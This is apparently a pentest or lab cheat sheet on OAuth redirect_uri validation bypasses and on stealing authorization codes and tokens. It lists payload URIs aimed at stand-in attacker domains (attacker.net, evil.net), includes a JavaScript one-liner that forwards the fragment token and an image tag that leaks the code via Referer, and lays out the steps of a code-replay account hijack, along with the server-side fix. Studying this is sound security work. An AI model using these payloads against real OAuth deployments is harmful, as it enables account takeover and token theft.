# redirect_uri bypasses and code/token theft

`redirect_uri` decides where the authorization code or access token is delivered. If validation is weak,
the attacker receives it. This is the most common and highest-impact OAuth bug.

## redirect_uri validation bypasses
Probe how the server validates it; try (one at a time, watch for acceptance):
- **Append / subdirectory** (starts-with check): add paths, query, fragment to the registered URI.
- **Path traversal**: `https://client-app.com/oauth/callback/../../some/page` (parsed back-end as
  `/some/page`), `callback%2f..%2fpath`.
- **Subdomain / suffix / prefix**: `https://attacker.client-app.com/callback` (subdomains allowed),
  `https://client-app.com.attacker.net/callback` (starts-with), unanchored regex `app\.com` ->
  `appXcom.attacker.net`.
- **localhost prefix**: if `localhost` URIs are auto-permitted in prod, register `localhost.attacker.net`.
- **Discrepancy strings** (parser differences between components):
  `https://default-host.com &@foo.evil-user.net#@bar.evil-user.net/`.
- **Duplicate-parameter pollution**: `...&redirect_uri=client-app.com/callback&redirect_uri=evil.net`.
- **response_mode switch**: change `query`->`fragment` or to `web_message`; this can alter redirect_uri
  parsing and allow a wider range of subdomains/URIs that are otherwise blocked.

## If you can only point within a whitelisted domain: proxy pages
Often you cannot set an external redirect_uri, but you CAN reach other pages/subdirectories on the
whitelisted domain (via traversal). Then find a gadget there that leaks the code/token off-site:
- **On-site open redirect** (the classic): `redirect_uri=https://client-app.com/redirect?url=attacker` or
  via traversal to `/post/next?path=attacker`. The auth server validates the domain; the open redirect
  forwards the code/token to you. For implicit flow the token is in the fragment; exfiltrate it with a
  tiny script on your page: `<script>location='/?'+document.location.hash.substr(1)</script>`.
- **Dangerous JS / web messaging (postMessage)**: a page that reads the query/fragment and forwards it;
  sometimes a multi-script gadget chain. (EXPERT PortSwigger "proxy page" lab.)
- **XSS**: inject JS on a whitelisted page to read the code/token and exfiltrate. Stealing the OAuth
  code/token via XSS beats the usual XSS limits (HttpOnly cookies, short session window) because you get
  the victim's account in YOUR browser.
- **HTML injection -> Referer leak**: if you can only inject HTML (CSP blocks JS), place
  `<img src="https://evil.net">`; some browsers send the full URL (with the code in the query) in the
  `Referer` header.

## Account hijacking via redirect_uri (code flow)
Even without an external redirect_uri you can steal the CODE and replay it:
1. Trick the victim's browser into an OAuth flow whose redirect_uri points to your capture endpoint (via a
   bypass above).
2. Capture the victim's authorization code before it is used.
3. Send that code to the client's LEGITIMATE `/callback` (original redirect_uri). The client exchanges it
   and logs you into the victim's account. You never need the client secret or the token.
Note: `state`/`nonce` do NOT prevent this - the attacker generates their own values. The real fix is the
server requiring and matching `redirect_uri` on the code exchange (server-to-server back-channel).

## Implicit-flow token leakage
With `response_type=token`, the access token lands in the URL fragment of redirect_uri. It leaks via:
browser history (fragment stored), `Referer` to any external resource the callback page loads, JS reading
`location.hash`, and server logs if the server sees the fragment. Any of the proxy-page gadgets above
forwards it. A stolen implicit token also lets you call the provider's `/userinfo` / resource server
directly, not just log into the client.

## Confirming
The finding requires the code/token actually arriving at your endpoint (exploit-server access log) OR a
replay that logs you into the victim. A redirect_uri the server echoes but then re-validates on exchange
is a false positive.
